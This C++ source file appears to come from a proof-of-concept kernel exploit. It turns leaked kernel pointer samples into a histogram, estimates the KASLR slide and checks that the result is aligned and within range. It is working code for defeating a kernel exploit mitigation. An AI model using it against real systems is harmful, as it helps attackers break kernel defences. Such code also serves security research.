#include <algorithm>
#include "../tools.h"
#include <cstdint>
#include <cstdio>
#include <sstream>
#include <vector>
#include "leak.h"
#include "../const.h"
// 直方图
void slide_from_samples(Print &print) {
    std::sort(kaddr.begin(), kaddr.end());

    unsigned long unit = 2*1024*1024; //kaslr 以 2MiB 为单位
    unsigned long base = kaddr[0] / unit * unit;//最低地址向下对齐2MiB
    std::vector<std::pair<unsigned long, unsigned long>> hist;//<左端点，数量>
    {
        int i = 0;
        for (auto &e: kaddr) {
            while (e >= base+unit*(i+1)) {
                ++i;
            }

            bool found = false;
            for (auto &p: hist) {
                if (p.first == base + unit*i) {
                    ++p.second;
                    found = true;
                    break;
                }
            }
            if (!found) {
                hist.emplace_back(base+unit*i, 1);
            }
        }
    }

    if (hist.empty()) {
        print.err("KASLR 直方图为空，无有效样本桶");
        exit(1);
    }
    {
        unsigned long long sum = 0;
        for (auto &[x1, x2]: hist) {
            sum += x2;
        }
        if (sum != kaddr.size()) {
            print.err("直方图计数异常: 桶总和=", sum, " 样本数=", kaddr.size());
            exit(1);
        }
    }
    //筛掉非_text指针：_text指针的[左端点，左端点+64MiB)必然包含几乎所有采样；非_text离群，反之；
    //取第一个99%的桶，如果没有取80%，再没有说明采样信息不足，终止程序
    struct BucketStat {
        unsigned long slide_mib;
        double pct;
    };
    std::vector<BucketStat> all_stats;
    all_stats.reserve(hist.size());
    unsigned long p99_slide = 0, p80_slide = 0;
    for (size_t i = 0; i < hist.size(); i++) {
        auto &[x, y] = hist[i];
        unsigned long cnt = 0;
        {
            size_t j = i;
            while (j < hist.size() && hist[j].first < x + 32*unit) {
                cnt += hist[j].second;
                ++j;
            }
        }
        unsigned long slide_now = (x + LINK_TEXTOFF - LINK_TEXT) / 1024 / 1024;
        double per = cnt * 100.0 / kaddr.size();
        all_stats.push_back({slide_now, per});
        if (p99_slide == 0 && per > 99.0) p99_slide = x + LINK_TEXTOFF - LINK_TEXT;
        if (p80_slide == 0 && per > 80.0) p80_slide = x + LINK_TEXTOFF - LINK_TEXT;
    }

    auto format_bucket = [](const BucketStat &b) {
        char buf[48];
        snprintf(buf, sizeof(buf), "%luMiB(%.2f%%)", b.slide_mib, b.pct);
        return std::string(buf);
    };

    // 默认按覆盖率降序展示 Top5 候选分布，避免低占比离群桶挤占主候选、也避免海量 0% 桶刷屏；
    // 详细模式或失败时再按地址顺序输出完整列表便于排查。
    std::vector<BucketStat> top_stats;
    for (const auto &b : all_stats) {
        if (b.pct >= 1.0) top_stats.push_back(b);
    }
    std::sort(top_stats.begin(), top_stats.end(), [](const BucketStat &a, const BucketStat &b) {
        if (a.pct != b.pct) return a.pct > b.pct;
        return a.slide_mib < b.slide_mib;
    });
    std::ostringstream summary;
    const size_t top_n = std::min<size_t>(5, top_stats.size());
    for (size_t i = 0; i < top_n; ++i) {
        if (i) summary << " | ";
        summary << format_bucket(top_stats[i]);
    }
    print("候选偏移分布 (64MiB 滑窗 Top5, 总桶数=", all_stats.size(), "): ",
          (top_n ? summary.str() : "无 >=1% 候选桶"));

    if (poc_verbose() || (p99_slide == 0 && p80_slide == 0)) {
        std::ostringstream full;
        for (size_t i = 0; i < all_stats.size(); ++i) {
            if (i) full << " | ";
            full << format_bucket(all_stats[i]);
        }
        print(poc_verbose() ? "[DBG] 完整滑窗直方图: " : "完整滑窗直方图: ", full.str());
    }

    //没有99%/80%的桶
    if (p99_slide == 0) {
        if (p80_slide == 0) {
            print.err("未找到覆盖率超过 80% 的连续 64MiB 区间，KASLR 偏移泄露失败");
            exit(1);
        }
        else {
            slide = p80_slide;
            print.warn("仅命中 80%~99% 置信区间，请留意是否存在离群采样干扰");
        }
    }
    else slide = p99_slide;

    // 保留 "(0x<hex> B)" 固定后缀，供 PowerShell 脚本解析 SLIDE。
    print("推算内核 KASLR 偏移: slide≈", slide >> 30, " GiB (", ultohex(slide, true), " B)");
    //重要保险
    if ((slide & 0x1FFFFFULL) - LINK_TEXTOFF != 0) {
        print.err("校验失败: slide - LINK_TEXTOFF 未按 2MiB 对齐，候选偏移不可信");
        exit(1);
    }
    if ((slide < MIN_SLIDE || slide >= MAX_SLIDE) && slide != 0) {
        print.err("校验失败: slide 超出有效范围 [64GiB, 192GiB) 且非 0，候选偏移不可信");
        exit(1);
    }
}